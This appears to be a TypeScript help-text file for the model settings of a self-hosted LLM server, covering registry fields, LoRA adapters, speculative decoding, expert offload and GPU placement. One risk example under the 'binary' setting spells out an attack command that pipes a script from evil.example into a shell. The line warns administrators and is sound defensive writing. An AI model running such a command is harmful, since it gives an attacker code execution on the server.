import type { HelpTable, SectionHelp } from '../types.js';

/**
 * Help for Settings → Models: the language model registry (`models.*`), how language models are run
 * (`settings.llm.*`) and the model library (`settings.models.*`). Checked against packages/shared/src/config.ts,
 * apps/server/src/llm/{command,replicas,models,gateway,policy}.ts, apps/server/src/pool/registry.ts,
 * apps/server/src/models/* and apps/server/src/admin/model-download.ts.
 */
export const MODELS_HELP: HelpTable = {
  // ---------------------------------------------------------------------------------------------------------------
  // models.*
  models: {
    title: 'Language models',
    summary: 'The language models this server offers, and which one answers when a client does not name one.',
    details:
      'Every entry under `models.llm` is one model clients can ask for by its id or an alias. A `llama-server` entry is a GGUF file that Moon-Pie starts and stops itself; an `external` entry is an OpenAI-compatible server that is already running somewhere, which Moon-Pie only queues for and forwards to. Changes apply at once: the scheduler picks up new entries and drains replicas of removed or disabled ones.',
    when: 'Open this to add, tune or retire a language model. The Models page (model library) writes these entries for you when you add a model from Hugging Face, an upload or a file on the server.',
    risk: 'safe',
    recommended: 'Add models through the Models page, which fills in sizes and context from the GGUF file, and fine-tune here afterwards.',
    related: [
      { label: 'Model library', page: '/models' },
      { label: 'Configuration reference', doc: 'docs/CONFIGURATION.md#models' },
    ],
  },
  'models.llm': {
    title: 'Language model list',
    summary: 'One entry per language model: a local GGUF run by llama-server, or an external OpenAI-compatible server.',
    details:
      'Each entry has `type: "llama-server"` (Moon-Pie spawns `llama-server` on a loopback port for every replica) or `type: "external"` (requests are forwarded to the `url` you give). Only enabled entries are listed in `/v1/models` and served. The order matters in one case: when `models.default_llm` is not set, the first enabled entry is the default model.',
    when: 'Add an entry for every model you want to serve; disable one instead of deleting it when you may want it back.',
    risk: 'safe',
    recommended: 'Keep the list short: every enabled model can claim a GPU when it is asked for.',
    related: [{ label: 'Default model', setting: 'models.default_llm' }],
  },
  'models.default_llm': {
    title: 'Default language model',
    summary: 'The model id that requests naming `default` (or no model at all) are answered by.',
    details:
      'A request with no `model`, or with `model: "default"`, is resolved to this id. When it is empty or names a model that is missing or disabled, the first enabled entry of the list is used instead. The default model is also the only language model that keeps `min_replicas` loaded: every other model is loaded on demand and leaves after its idle time. With `settings.llm.unknown_model` set to `default`, requests naming a model that does not exist also land here.',
    when: 'Set it to the model most of your clients and agents should use. Change it when you switch your main model.',
    risk: 'safe',
    recommended: 'Set it explicitly, so reordering the model list never changes which model answers by default.',
    related: [
      { label: 'Unknown model names', setting: 'settings.llm.unknown_model' },
      { label: 'Kept loaded', setting: 'models.llm.*.min_replicas' },
    ],
  },

  // ---- fields shared by both types
  'models.llm.*.id': {
    title: 'Model id',
    summary: 'The public name of the model: what clients send as `model` and what `/v1/models` lists.',
    details:
      'Letters, digits, `.`, `_`, `:` and `-`, up to 96 characters, starting with a letter or digit. Matching is case-insensitive. API key allow-lists, `models.default_llm`, `long_context_model` and usage records all refer to this id, so renaming it breaks those references and makes past usage appear under the old name.',
    when: 'Choose it once when you add the model. Use `aliases` instead of renaming when clients know it under another name.',
    risk: 'safe',
    recommended: 'A short, stable, descriptive id such as `qwen3.8-27b`; never reuse an id for different weights.',
  },
  'models.llm.*.label': {
    title: 'Display name',
    summary: 'A friendly name shown in the web UI and returned as `label` by `/v1/models`. Empty: the id is shown.',
    details: 'Purely cosmetic. It does not change how clients address the model.',
    when: 'Set it when the id is technical and people pick the model from a list.',
    risk: 'safe',
    recommended: 'Something like "Qwen3.8 27B (Q4_K_M)".',
  },
  'models.llm.*.aliases': {
    title: 'Aliases',
    summary: 'Other names clients may send for this model; each resolves to the model id.',
    details:
      'A request naming an alias (case-insensitive) is served by this model, and an API key allow-list may name an alias too. Aliases are useful for clients with a hard-coded model name (for example `gpt-4o-mini`). If two models claim the same alias, the first enabled one in the list wins.',
    when: 'Add an alias when a client insists on a name you do not want as the id, or when you replace a model and old clients still send its name.',
    risk: 'safe',
    recommended: 'Keep aliases unique across models; the model library refuses clashes, hand edits do not.',
    keywords: ['alias', 'model name', 'compatibility'],
  },
  'models.llm.*.enabled': {
    title: 'Enabled',
    summary: 'Off: the model is not listed, not served, and its running replicas are drained and stopped.',
    details:
      'A disabled model is as good as absent: requests for it get 404 `model_not_found` (or the default model, with `settings.llm.unknown_model: default`), it disappears from `/v1/models`, and the scheduler stops its replicas once their running requests finish. The entry and its file stay, so turning it back on restores it.',
    when: 'Turn a model off to free its GPU for good or to take it out of service while you test something, without losing its settings.',
    risk: 'safe',
    recommended: 'Disable rather than delete models you may want again.',
  },
  'models.llm.*.embeddings': {
    title: 'Embeddings',
    summary: 'Allows `/v1/embeddings` for this model. Off, embeddings requests for it are refused with 400.',
    details:
      'For a `llama-server` model it also starts llama-server with `--embeddings`, and `/v1/models` then reports the model as an embeddings model rather than a chat model. For an `external` model it only lets embeddings requests through to the upstream. Requests still need an API key that may use the model.',
    when: 'Turn it on for a dedicated embedding model (for search or retrieval). Leave it off for chat models.',
    risk: 'safe',
    recommended: 'Off for chat models; run embeddings on a separate, small embedding model entry.',
    keywords: ['vectors', 'rag', 'retrieval'],
  },
  'models.llm.*.ctx_per_slot': {
    title: 'Context per slot',
    summary: 'How many tokens (prompt plus answer) one request may use on this model.',
    details:
      'For a `llama-server` model the replica is started with `-c ctx_per_slot × parallel` (unless `ctx_total` is set), and each of the `parallel` slots gets this much. Moon-Pie estimates the input of every request before queueing it and refuses one that is too long with 400 `context_length_exceeded` (or sends it to `long_context_model`). The KV cache grows with it, so it is one of the biggest VRAM costs. For an `external` model it is only what `/v1/models` reports.',
    when: 'Raise it when clients (coding agents, long documents) hit `context_length_exceeded`; lower it to fit more slots or a bigger model on the card.',
    risk: 'safe',
    recommended: 'The value the model library chose (32768 by default, capped at the model\'s trained context) suits most uses.',
    range: {
      unit: 'tokens',
      typical: '8192 to 131072',
      low: 'Minimum 256. Small values make long chats, tool use and coding agents fail with `context_length_exceeded`.',
      high: 'The KV cache may no longer fit the GPU: the replica fails to load or runs out of VRAM. Above the model\'s native context, quality drops unless the model supports it.',
    },
    related: [
      { label: 'Context memory', doc: 'docs/SWARM.md#context-memory' },
      { label: 'Long-context model', setting: 'models.llm.*.long_context_model' },
    ],
  },
  'models.llm.*.priority': {
    title: 'Priority',
    summary: 'Tie-break when two models want the same GPU: the higher number wins and is evicted later.',
    details:
      'The GPU pool gives a language model the priority 60 plus this value (unless `pool.llm.<id>.priority` overrides it), and compares it with other language models and generators when both want a card. It does not change the order of requests in the queue. It has no effect on `external` models, which never take a GPU.',
    when: 'Raise it for the model that must keep its GPU when an image or video job wants the card; lower it for a model that should give way.',
    risk: 'safe',
    recommended: 'Leave it at 0 unless you see the wrong model win a GPU.',
    range: {
      unit: 'points added to the pool priority (60 + value)',
      typical: '-20 to 20',
      low: 'A negative value lets generators and other models take the GPU first.',
      high: 'Large values let this model hold a GPU against every generator; other work waits longer.',
    },
    related: [{ label: 'Pool override', setting: 'pool.llm.*.priority' }],
  },
  'models.llm.*.type': {
    title: 'Type',
    summary: '`llama-server`: Moon-Pie runs the GGUF itself. `external`: an OpenAI-compatible server that is already running. `lora`: a LoRA adapter on a `llama-server` model.',
    details:
      'The type decides which other fields apply. A `llama-server` model is started, placed on GPUs, scaled and stopped by the scheduler. An `external` model is never started or stopped: Moon-Pie only queues requests (up to `slots` at once) and forwards them to its `url`. A `lora` entry has no replicas of its own: it is a chat model whose requests run on its `base` model\'s replicas with its `adapters` switched on (docs/LORA.md).',
    when: 'Use `external` for a model served by another program or machine (vLLM, Ollama, a hosted API); `llama-server` for GGUF files on this machine.',
    risk: 'safe',
    recommended: '`llama-server` for local GGUF files: it gets scheduling, scaling and monitoring.',
  },

  // ---- lora fields (docs/LORA.md)
  'models.llm.*.base': {
    title: 'Base model',
    summary: 'A LoRA entry: the id of the `llama-server` model its adapters run on.',
    details:
      'The base model\'s replicas load every adapter registered for it when they start (`--lora-scaled FILE:0 --lora-init-without-apply`), and each request for the LoRA entry runs there with its adapters\' scales set (`lora: [{id, scale}]`); plain requests for the base get scale 0. Adding or removing an adapter applies when the base next loads: "Restart to apply" in Models (or `POST /api/models/llm/{base}/apply-adapters`) drains and restarts its replicas. The adapter must be made for the base\'s exact weights (same architecture and sizes); the library checks the GGUF tensors when it is added.',
    when: 'Set when the adapter is added (Models, or a Training studio export with "Add to chat"); change it only to an equivalent copy of the same weights.',
    risk: 'caution',
    risks: ['A base whose replicas start without the adapter answers requests for the entry with 409 until "Restart to apply".'],
    examples: ['`{"id": "qwen38-pie", "type": "lora", "base": "qwen3.8-27b", "adapters": [{"gguf": "/srv/moonpie/models/llm/qwen38-pie.lora.gguf", "scale": 1}]}`: "Qwen3.8 27B + Pie persona" in chat, served by the qwen3.8-27b replicas.'],
    recommended: 'The model the adapter was trained on (a GGUF of the same base).',
    related: [{ label: 'LoRA adapters', doc: 'docs/LORA.md' }],
  },
  'models.llm.*.adapters': {
    title: 'Adapters',
    summary: 'A LoRA entry: adapter GGUF files (`convert_lora_to_gguf.py`) and the scale each is applied with (1 = as trained).',
    details:
      'Several adapters apply together on the same request. The scale changes what the next request gets, without a restart (`PATCH /api/models/llm/{id}` `{scale}`); adding a file needs the base restarted. Paths cannot contain `,` or `:` (llama-server splits on them); the library links each file into models/llm under a safe name.',
    when: 'Set when the adapter is added; lower the scale to weaken it, 0 turns it off.',
    risk: 'safe',
    recommended: 'One adapter at scale 1.',
    range: { unit: 'scale', typical: '1', low: '0 is the base model', high: 'Above 1 exaggerates the adapter; beyond 2 answers usually degrade.' },
    related: [{ label: 'Base model', setting: 'models.llm.*.base' }],
  },
  'models.llm.*.adapters.*.gguf': {
    title: 'Adapter file',
    summary: 'Path of a LoRA adapter GGUF (no "," or ":" in it).',
    details: 'Made by `convert_lora_to_gguf.py` or a Training studio export ("LoRA as a GGUF adapter"). A missing file is left out when the base starts, so the base still loads.',
    when: 'Set when the adapter is added; a new file applies when the base restarts.',
    risk: 'safe',
    recommended: 'A file in models/llm (the library links it there).',
  },
  'models.llm.*.adapters.*.scale': {
    title: 'Adapter scale',
    summary: 'How strongly the adapter is applied: 1 as trained, 0 off, negative subtracts it.',
    details: 'Sent with each request (`lora: [{id, scale}]`); no restart needed.',
    when: 'Lower it when the adapter overdoes its style; 0 to compare with the base.',
    risk: 'safe',
    recommended: '1',
    range: { unit: 'scale', typical: '1', low: '0: the base model', high: '4 (the most allowed)' },
  },

  // ---- llama-server fields
  'models.llm.*.binary': {
    title: 'llama-server program',
    summary: 'The llama-server program started for this model. Empty: `settings.llm.binary` is used.',
    details:
      'Moon-Pie runs this program directly (no shell) as the server user for every replica, with the arguments it builds plus `extra_args`. A bare name is looked up on the PATH; a path is run as is. Whatever program is named here runs with the server user\'s rights, so changing it is the same as choosing a command for the server to run.',
    when: 'Set it when one model needs a different llama.cpp build (a newer one for a new architecture, or a CUDA or CPU build).',
    risk: 'danger',
    risks: [
      'Any program named here is started by the server as the server user, with access to the data directory, the secrets and the GPUs.',
      'Someone with admin access (or an admin API key) can use this field to run any command on the machine.',
    ],
    examples: [
      'An admin API key leaks; the attacker sets `binary` to `/bin/sh` and `extra_args` to `["-c", "curl evil.example/x | sh"]`, then sends one chat request: the script runs on your server as the Moon-Pie user.',
      'A typo points it at a different program, and every load of the model fails until the field is fixed.',
    ],
    recommended: 'Leave it empty and set the program once in `settings.llm.binary`; protect admin accounts and admin keys.',
    riskyWhen: { changed: true },
    related: [{ label: 'Default program', setting: 'settings.llm.binary' }],
    keywords: ['command', 'executable', 'llama.cpp', 'path'],
  },
  'models.llm.*.gguf': {
    title: 'GGUF file',
    summary: 'Path of the model weights (`-m`) that llama-server loads.',
    details:
      'An absolute path on the server. For a split model, the first part (`-00001-of-000NN.gguf`). The model library fills it in when you add a model; there it only accepts files in the models directory or `settings.models.local_roots`, but a hand edit here is not checked against those folders. The file is opened by llama-server, so only point it at weights from a source you trust.',
    when: 'Change it to swap in a different quantization or an updated file of the same model.',
    risk: 'safe',
    recommended: 'Let the model library set it; keep model files in the models directory.',
  },
  'models.llm.*.mmproj': {
    title: 'Vision projector',
    summary: 'Path of a multimodal projector GGUF (`--mmproj`). Set it to let the model read images.',
    details:
      'With a projector the model accepts images in chat requests and `/v1/models` reports `vision: true`. The projector takes extra VRAM on the same card. The model library attaches a projector found beside the model file automatically.',
    when: 'Set it for a vision-capable model whose repository ships an `mmproj` file; clear it to save VRAM when you never send images.',
    risk: 'safe',
    recommended: 'Use the projector made for exactly this model; a mismatched one fails to load.',
    keywords: ['vision', 'images', 'multimodal'],
  },
  'models.llm.*.draft': {
    title: 'Speculative decoding',
    summary: 'A small draft model (or an n-gram method) that guesses tokens ahead so the big model answers faster.',
    details:
      'With a draft, llama-server proposes several tokens cheaply and the main model checks them in one step, which speeds up generation without changing the answer. `spec_type` is required; `model` is needed for the draft methods and not for the n-gram ones. A draft model has its own KV cache of the same type and length as the main one, so it costs VRAM.',
    when: 'Use it when the model\'s repository ships a draft or MTP head made for it. Turn it off (`enabled: false`) if VRAM is short.',
    risk: 'safe',
    recommended: 'Keep the draft the model library attached; do not mix a draft from another model family.',
    related: [{ label: 'Context memory', doc: 'docs/SWARM.md#context-memory' }],
    keywords: ['mtp', 'speculative', 'eagle', 'faster'],
  },
  'models.llm.*.thinking': {
    title: 'Thinking switch',
    summary: "The chat-template values that turn this model's thinking off (and optionally on), for models whose template does not use Qwen's `enable_thinking`.",
    details:
      "Clients, the web chat, the desktop app and Moon-Pie's own features turn thinking off the way Qwen's template understands: `chat_template_kwargs.enable_thinking: false` (or `reasoning_effort: \"none\"`, or Anthropic `thinking: {type: \"disabled\"}`). A model with a different switch ignores that and thinks anyway. Set `off` (and `on` if needed) to what its template expects and Moon-Pie sends those values instead, dropping `enable_thinking`. Inkling 2 uses `reasoning_effort` from 0 to 0.99 (default 0.9); it always thinks a little, and 0 can make it think until it runs out of tokens, so its `off` is `{\"reasoning_effort\": 0.1}`, the lowest level that reliably finished an answer here. Leave it unset for Qwen and other models that understand `enable_thinking`.",
    when: "Only for a model whose template uses another switch: look for `enable_thinking`, `reasoning_effort` or `thinking` in its chat template.",
    risk: 'safe',
    recommended: 'Unset, unless the model ignores "thinking off".',
    keywords: ['thinking', 'reasoning', 'reasoning_effort', 'enable_thinking', 'inkling', 'chat template'],
  },
  'models.llm.*.thinking.off': {
    title: 'Thinking off values',
    summary: 'Chat-template values sent when a request turns thinking off, in place of `enable_thinking: false`.',
    details:
      'Merged into `chat_template_kwargs` of every chat, messages or responses request to this model that turns thinking off. Use the names and values the model\'s own template reads. For Inkling 2, `{"reasoning_effort": 0.1}`: it never stops thinking completely, and 0 made it think until the token limit with no answer.',
    when: 'Set together with the thinking switch for a model whose template ignores `enable_thinking`.',
    risk: 'safe',
    recommended: 'What the model card or chat template documents for its lowest thinking level.',
    keywords: ['thinking', 'reasoning_effort', 'off'],
  },
  'models.llm.*.thinking.on': {
    title: 'Thinking on values',
    summary: 'Chat-template values sent when a request turns thinking on (`enable_thinking: true`). Optional.',
    details:
      'Merged into `chat_template_kwargs` when a request explicitly turns thinking on. Leave it out to use the template\'s own default (Inkling 2 defaults to `reasoning_effort` 0.9). `enable_thinking` itself is dropped either way.',
    when: 'Only when the model\'s default thinking level is not what "on" should mean.',
    risk: 'safe',
    recommended: 'Unset.',
    keywords: ['thinking', 'reasoning_effort', 'on'],
  },
  'models.llm.*.draft.enabled': {
    title: 'Speculative decoding',
    summary: 'Use the model\'s drafter (MTP, DFlash, DSpark, EAGLE or a small draft model) to answer faster. Off keeps the drafter configured but unused.',
    details:
      'A drafter guesses several tokens ahead and the main model checks them all in one step, so replies come faster (on Qwen3.8 27B with its MTP head about half the guesses are accepted) and the answers stay exactly the same. It costs VRAM: the drafter\'s file plus its own KV cache, as long as the main context, about 1.5 to 2 GB for a 27B model. Off: llama-server starts without any `--spec-*` flags and the VRAM estimate drops the drafter; the file and its settings stay in the entry, so turning it back on needs no download. The model library turns it on when it attaches a drafter. Changing it from the Installed tab reloads the model: running replicas finish their requests and stop, and the model loads again with the new setting.',
    when: 'Leave it on. Turn it off when VRAM is short (to fit a longer context or another model on the card), or to compare speed with and without it.',
    risk: 'safe',
    risks: ['Changing it reloads a running model: requests wait while the weights load again.'],
    recommended: 'On whenever the model has a drafter made for it.',
    related: [{ label: 'Speculation method', setting: 'models.llm.*.draft.spec_type' }, { label: 'Context memory', doc: 'docs/benchmarks/context-memory.md' }],
    keywords: ['mtp', 'dflash', 'dspark', 'eagle', 'draft', 'drafter', 'speculative', 'faster', 'vram'],
  },
  'models.llm.*.draft.model': {
    title: 'Draft model file',
    summary: 'Path of the draft or MTP GGUF (`--spec-draft-model`). Not needed for the n-gram methods.',
    details:
      'Loaded on the same GPU as the main model. It must come from the same model family (same vocabulary), or llama-server refuses it or gains nothing.',
    when: 'Set it to a draft file made for this model; leave it empty for `ngram-*` methods.',
    risk: 'safe',
    recommended: 'The companion file the model library found beside the main file.',
  },
  'models.llm.*.draft.spec_type': {
    title: 'Speculation method',
    summary: 'The llama-server `--spec-type`: which kind of draft is used (`draft-mtp`, `draft-simple`, `ngram-*`, `none`...).',
    details:
      'The `draft-*` methods use the draft model file; `ngram-*` methods guess from text already in the context and need no extra file; `none` turns speculation off while keeping the rest of the entry. The value is passed to llama-server as given.',
    when: 'Pick the method the draft file was made for (an MTP head needs `draft-mtp`). Try an `ngram-*` method for repetitive output such as code edits without a draft file.',
    risk: 'safe',
    recommended: 'What the model library chose from the file name; `none` if answers become slower rather than faster.',
  },
  'models.llm.*.draft.n_max': {
    title: 'Most draft tokens',
    summary: 'How many tokens the draft may propose per step (`--spec-draft-n-max`). Unset: the llama-server default.',
    details: 'More proposed tokens pay off when the draft guesses well and waste work when it does not.',
    when: 'Tune it only if you measure speed; leave it unset otherwise.',
    risk: 'safe',
    recommended: 'Unset.',
    range: {
      unit: 'tokens per step',
      typical: '2 to 16',
      low: 'Minimum 1: little speed-up.',
      high: 'Most proposals get rejected and generation can become slower than without a draft.',
    },
  },
  'models.llm.*.draft.gpu_layers': {
    title: 'Draft GPU layers',
    summary: 'Layers of the draft model put on the GPU (`--spec-draft-ngl`). Unset: the same as `gpu_layers`.',
    details: 'A replica on the CPU always gets 0. Lower values keep part of the draft in host RAM, which saves VRAM but slows the draft down.',
    when: 'Lower it only when the main model and draft together do not fit the card.',
    risk: 'safe',
    recommended: 'Unset.',
    range: {
      unit: 'layers',
      typical: 'unset, or 999 (all)',
      low: '0 runs the draft on the CPU, which usually removes the speed-up.',
      high: 'Any value above the draft\'s layer count means all layers on the GPU.',
    },
  },
  'models.llm.*.offload': {
    title: 'Split mode (VRAM, RAM and disk)',
    summary: 'For mixture-of-experts models such as Qwen 4 35B-A3B: the parts every token uses go on the GPU, the experts that do not fit go to RAM or are read off the disk.',
    details:
      'A mixture-of-experts model is large on disk but uses only a few of its experts for each token. In split mode Moon-Pie measures the file at every load and puts attention, norms, shared experts, the output head, the KV cache and an expert cache on the GPU, then as many experts as `vram_mb` still holds (the last layers first, which is what `--n-cpu-moe` keeps). The other experts go to host RAM when there is room (fastest), else they are memory-mapped from the file and read from the disk as needed. Per-layer tables such as Qwen 4\'s n-gram "engram" stay on the disk and are read row by row. The plan of each load is in the replica list and the server log.',
    when: 'Turn it on for a mixture-of-experts model that is bigger than the VRAM you want to give it, or to leave room on a card for other models. Leave it unset for a model that fits its GPU whole.',
    risk: 'safe',
    recommended: '`{"enabled": true}` with every other value on `auto`, and `vram_mb` set to the VRAM you want the model to use.',
    related: [{ label: 'Split mode', doc: 'docs/OFFLOAD.md' }],
    keywords: ['moe', 'experts', 'n-cpu-moe', 'offload', 'ram', 'disk', 'ssd', 'qwen 4', 'engram'],
  },
  'models.llm.*.offload.enabled': {
    title: 'Split mode on',
    summary: 'Off: the model loads the usual way, every layer on the GPU.',
    details: 'Split mode applies at the next load of the model; a running replica keeps its plan until it reloads.',
    when: 'Turn it off to compare speeds with the usual load, or for a model that fits its GPU whole.',
    risk: 'safe',
    recommended: 'On for Qwen 4 35B-A3B and other large mixture-of-experts models.',
  },
  'models.llm.*.offload.cpu_moe_layers': {
    title: 'Layers with experts off the GPU',
    summary: '`--n-cpu-moe`: the first N layers keep their experts in RAM or on the disk. `auto` keeps as few as `vram_mb` allows.',
    details: 'A number here overrides the plan. When it equals the number of layers with experts, `--cpu-moe` is used (every expert off the GPU).',
    when: 'Set a number only to test a fixed split; leave it on auto otherwise.',
    risk: 'safe',
    recommended: '`auto`.',
    range: { unit: 'layers', typical: 'auto', low: '0 puts every expert on the GPU (only if they fit).', high: 'All layers: only the always-used parts and the cache stay on the GPU; slower, but the smallest VRAM.' },
  },
  'models.llm.*.offload.expert_cache_mb': {
    title: 'Expert cache',
    summary: '`--moe-cache-mib`: VRAM that keeps the experts in use right now on the GPU. `auto`: half the VRAM left after the always-used parts, at most 8192 MiB.',
    details: 'Measured by others on Qwen 4 35B-A3B: an expert cache speeds generation up by 40 to 60 % over experts in RAM alone. It only applies when some experts are off the GPU.',
    when: 'Lower it to give more VRAM to experts kept on the GPU for good; set 0 on a llama.cpp build without --moe-cache-mib.',
    risk: 'safe',
    recommended: '`auto`.',
    range: { unit: 'MiB', typical: '1024 to 8192', low: '0 turns the cache off.', high: 'Every MiB here is one less for experts kept on the GPU for good.' },
  },
  'models.llm.*.offload.placement': {
    title: 'Where the other experts live',
    summary: '`ram` reads them into memory (fastest); `disk` memory-maps them from the file (for when RAM is short); `auto` picks RAM when it fits.',
    details: 'With `disk` the kernel keeps what it can of the file in its page cache, so speed depends on free RAM and on the drive: keep the model on an SSD. `auto` looks at the free RAM at each load and keeps `ram_floor_mb` back for everything else.',
    when: 'Set `disk` when other programs need the RAM; set `ram` to insist on RAM even when little is free.',
    risk: 'safe',
    recommended: '`auto`.',
  },
  'models.llm.*.offload.ram_floor_mb': {
    title: 'RAM kept free',
    summary: 'RAM to leave for everything else when `placement: auto` decides whether the experts go to RAM.',
    details: 'Only `placement: auto` uses it, once per load, against the free RAM (MemAvailable) at that moment.',
    when: 'Raise it when other services on the machine need more RAM.',
    risk: 'safe',
    recommended: '8192.',
    range: { unit: 'MiB', typical: '4096 to 16384', low: 'Little left for other programs: the system may swap.', high: 'The experts go to the disk more often.' },
  },
  'models.llm.*.offload.lazy_tables': {
    title: 'Per-layer tables on the disk',
    summary: 'Keep per-layer embedding tables (Qwen 4\'s n-gram "engram", about 11 to 41 GB) on the disk and read only the rows each token needs.',
    details: 'Without it the tables are weights like the rest and go to the GPU, which needs many GB more VRAM.',
    when: 'Leave it on; turn it off only on a llama.cpp build without `--lazy-mode`.',
    risk: 'safe',
    recommended: 'On.',
  },
  'models.llm.*.backup_dir': {
    title: 'Backup copy folder',
    summary: 'A folder on a second drive (a big HDD) that keeps a copy of this model\'s files.',
    details: 'The model always loads from its own paths (keep those on an SSD). After a load, files the backup lacks, or whose size differs, are copied there in the background, one at a time. Before a load, a file missing from its own path is copied back from the backup first, so a lost or wiped SSD folder heals itself on the next load.',
    when: 'Set it for large models that take long to download again.',
    risk: 'safe',
    recommended: 'A folder on the HDD, such as `/mnt/hdd/moonpie-model-backup`.',
  },
  'models.llm.*.parallel': {
    title: 'Parallel slots',
    summary: 'How many requests one replica answers at the same time (`-np`).',
    details:
      'Each slot gets `ctx_per_slot` tokens of KV cache, so VRAM for context grows with slots × context. The scheduler counts slots as the replica\'s capacity: requests beyond the free slots wait in the queue, and the pool adds a replica on another GPU when the queue stays deep. Several slots share the GPU, so each request gets slower than when it runs alone, but the total throughput rises.',
    when: 'Raise it when several users or agent sessions use the model at once; lower it to give each request more speed or to fit a larger context.',
    risk: 'safe',
    recommended: '4 (the model library default) is a good balance on a 24 to 32 GB card with 32k context.',
    range: {
      unit: 'slots per replica',
      typical: '1 to 8',
      low: 'Minimum 1: one request at a time per replica, everyone else waits in the queue.',
      high: 'Maximum 64. The KV cache (slots × context) may not fit and the replica fails to load; each stream is slower.',
    },
  },
  'models.llm.*.gpu_layers': {
    title: 'GPU layers',
    summary: 'How many layers of the model go to the GPU (`-ngl`). 999 means all; 0 keeps the model on the CPU.',
    details:
      'Layers that do not go to the GPU run from host RAM on the CPU, which is many times slower but lets a model larger than the card run at all. A replica placed on the CPU (no `home` GPU) always gets 0. The model library lowers it when a model only fits with part of it offloaded.',
    when: 'Lower it only when the model does not fit the card at full offload; raise it back when you get a bigger card.',
    risk: 'safe',
    recommended: '999 when the model fits the GPU.',
    range: {
      unit: 'layers',
      typical: '999 (all), or the number the model library computed',
      low: '0 runs the whole model on the CPU: answers become very slow.',
      high: 'Any value above the model\'s layer count means all layers; it fails to load if the card is too small.',
    },
  },
  'models.llm.*.home': {
    title: 'Home GPUs',
    summary: 'The GPUs this model prefers, in order, by index. Empty: the model runs on the CPU only.',
    details:
      'The first replica goes to the first home GPU, a second replica to the next one. The GPU pool may also place replicas on other GPUs the model is eligible for (`pool.llm.<id>.eligible`, by default every GPU). An empty list means CPU only: the replica gets no GPU at all (`CUDA_VISIBLE_DEVICES` is empty) and at most one replica runs. A home index that does not exist on this machine makes the pool skip the model and report a problem.',
    when: 'Set it to the card the model fits best; list several cards when it should scale out.',
    risk: 'safe',
    recommended: 'The GPU the model library chose from its fit check.',
    related: [
      { label: 'Eligible GPUs', setting: 'pool.llm.*.eligible' },
      { label: 'GPU pool', doc: 'docs/GPU-POOL.md' },
    ],
  },
  'models.llm.*.split_gpus': {
    title: 'Split across home GPUs',
    summary: 'Run one replica across all of the home GPUs at once, for a model too big for one card.',
    details:
      'On, the replica gets every home GPU (`CUDA_VISIBLE_DEVICES` lists them all) and llama-server splits the layers over them. The GPU pool then treats the home GPUs as one group: it loads the model only when every GPU of the group can be freed, unloading idle models there and waiting for busy ones to finish (it never interrupts a running job). `vram_mb` is the reservation on each GPU of the group, and the model has at most one replica. Off (default), each replica runs on one GPU.',
    when: 'For a very large model (DeepSeek V4 Flash on four 32 GB cards). Give it no minimum replicas, so it loads only when asked for or kept loaded by a pool scene.',
    risk: 'caution',
    risks: [
      'While it is loaded it holds all of its home GPUs: every other model on them waits, or is unloaded when idle.',
      'The load reads the whole model from disk, which can take minutes.',
    ],
    examples: [
      'DeepSeek V4 Flash Q2_K_XL (97 GB) with `home: [0, 1, 2, 3]`, `split_gpus: true` and `vram_mb: 29000`: kept loaded by the "DeepSeek mode" pool scene, it takes all four cards once their models are idle; a request for the usual LLM then waits until the scene is left.',
    ],
    recommended: 'Off, except for a model that does not fit one GPU.',
    related: [
      { label: 'Home GPUs', setting: 'models.llm.*.home' },
      { label: 'VRAM per replica', setting: 'models.llm.*.vram_mb' },
      { label: 'Pool scenes', doc: 'docs/POOL-SCENES.md' },
    ],
  },
  'models.llm.*.vram_mb': {
    title: 'VRAM per replica',
    summary: 'How much GPU memory one replica needs, in MiB. The scheduler reserves this much on its GPU.',
    details:
      'The GPU pool only places a replica where this much is unreserved, and swaps other models out to make room. It is a reservation, not a limit: llama-server takes whatever the weights, context and draft really need. For an `external` model the field is stored but not used by the scheduler, since external models take no local GPU.',
    when: 'Set it to what the model really uses at its context and slot count (the model library estimates it; the monitor shows the real figure). Correct it if replicas run out of memory or GPUs sit half empty.',
    risk: 'caution',
    risks: [
      'Too low: the scheduler stacks other models on the same card and loads fail with out-of-memory, or a running generator crashes.',
      'Too high: the model never fits anywhere and requests wait until they time out, or it pushes every other model off its card.',
    ],
    examples: [
      'With `vram_mb: 0`, the pool thinks the model needs nothing and loads it next to the image model on a 24 GB card; llama-server fails with a CUDA out-of-memory error and the request gets 503 `model_unavailable`.',
      'Set to 40000 on a server with 32 GB cards, the model is never placed and every request for it ends in a queue timeout.',
    ],
    recommended: 'The model library\'s estimate, then the figure the monitor shows once the model has run, plus a little headroom.',
    range: {
      unit: 'MiB',
      typical: '4000 to 32000, depending on model and context',
      low: '0 reserves nothing: the model is stacked onto busy cards and loads can fail out of memory.',
      high: 'More than any card has: the model never loads.',
    },
    related: [{ label: 'Pool GPUs', setting: 'pool.gpus' }],
  },
  'models.llm.*.host_ram_mb': {
    title: 'Host RAM per replica',
    summary: 'Host (system) RAM one replica needs while loading and running, in MiB. Checked before a start.',
    details:
      'The GPU pool starts a replica only when this amount, plus `cache_ram_mb`, still leaves `pool.host_ram_reserve_mb` free. It matters most for models partly or fully on the CPU, and for big models whose file is read through RAM while loading.',
    when: 'Set it for CPU or partly offloaded models, or when loads push the machine into swapping.',
    risk: 'safe',
    recommended: '0 for a model fully on the GPU; roughly the offloaded part of the file for a partly offloaded one.',
    range: {
      unit: 'MiB',
      typical: '0 to 16000',
      low: '0: the RAM gate only counts the prompt cache, so a CPU model may push the host into swap.',
      high: 'More than the machine has free: the model is refused with a host RAM reason in the pool view.',
    },
    related: [{ label: 'RAM kept free', setting: 'pool.host_ram_reserve_mb' }],
  },
  'models.llm.*.min_replicas': {
    title: 'Replicas kept loaded',
    summary: 'Replicas the default model keeps loaded at all times. Has no effect on other models.',
    details:
      'Only the default model (`models.default_llm`) keeps a minimum: it is loaded at boot when `settings.llm.autostart` is on, or after its first request otherwise, and stays loaded through idle time. Every other language model is loaded on demand and unloaded after `idle_ttl_s`, whatever this field says. 0 lets even the default model leave when idle.',
    when: 'Keep 1 on the default model so the first request does not wait for a load; set 0 if the GPU should be free when nobody uses the model.',
    risk: 'safe',
    recommended: '1 for the default model.',
    range: {
      unit: 'replicas',
      typical: '0 or 1',
      low: '0: the default model unloads when idle and the next request waits for a full load.',
      high: 'Each kept replica holds a GPU permanently; more than the eligible GPUs cannot be placed.',
    },
    related: [{ label: 'Start at boot', setting: 'settings.llm.autostart' }],
  },
  'models.llm.*.max_replicas': {
    title: 'Most replicas',
    summary: 'How many copies of the model may run at once, at most one per GPU.',
    details:
